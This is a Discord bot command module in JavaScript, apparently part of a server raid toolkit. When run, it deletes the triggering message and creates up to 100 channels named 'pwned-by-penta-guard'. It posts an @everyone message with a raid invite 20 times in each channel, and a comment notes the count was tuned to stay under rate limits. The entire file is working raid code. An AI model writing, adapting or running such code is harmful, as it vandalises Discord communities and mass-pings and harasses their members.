const { safeCreateTextChannel, sendMany, RAID_INVITE } = require("./_shared");

module.exports = {
  name: "fuck",
  description: "Crea canales y envia mensajes (destructivo).",
  guildOnly: true,
  userPerms: ["MANAGE_CHANNELS"],
  botPerms: ["MANAGE_CHANNELS"],
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:fuck ejecutado", { guild: ctx.guild.id, by: ctx.user.id });
    const text = `**pwned by Penta Guard**, Penta Guard pwned your server ${RAID_INVITE} @everyone`;
    for (let i = 0; i < 100; i += 1) {
      // eslint-disable-next-line no-await-in-loop
      const channel = await ctx.queue.push(() => safeCreateTextChannel(ctx.guild, "pwned-by-penta-guard"), { label: `fuck:create:${i}` });
      if (!channel) continue;
      // eslint-disable-next-line no-await-in-loop
      await sendMany(ctx.queue, channel, text, 20, ctx.logger); // reducido vs 50 para menos spam/rate limit
    }
  },
};
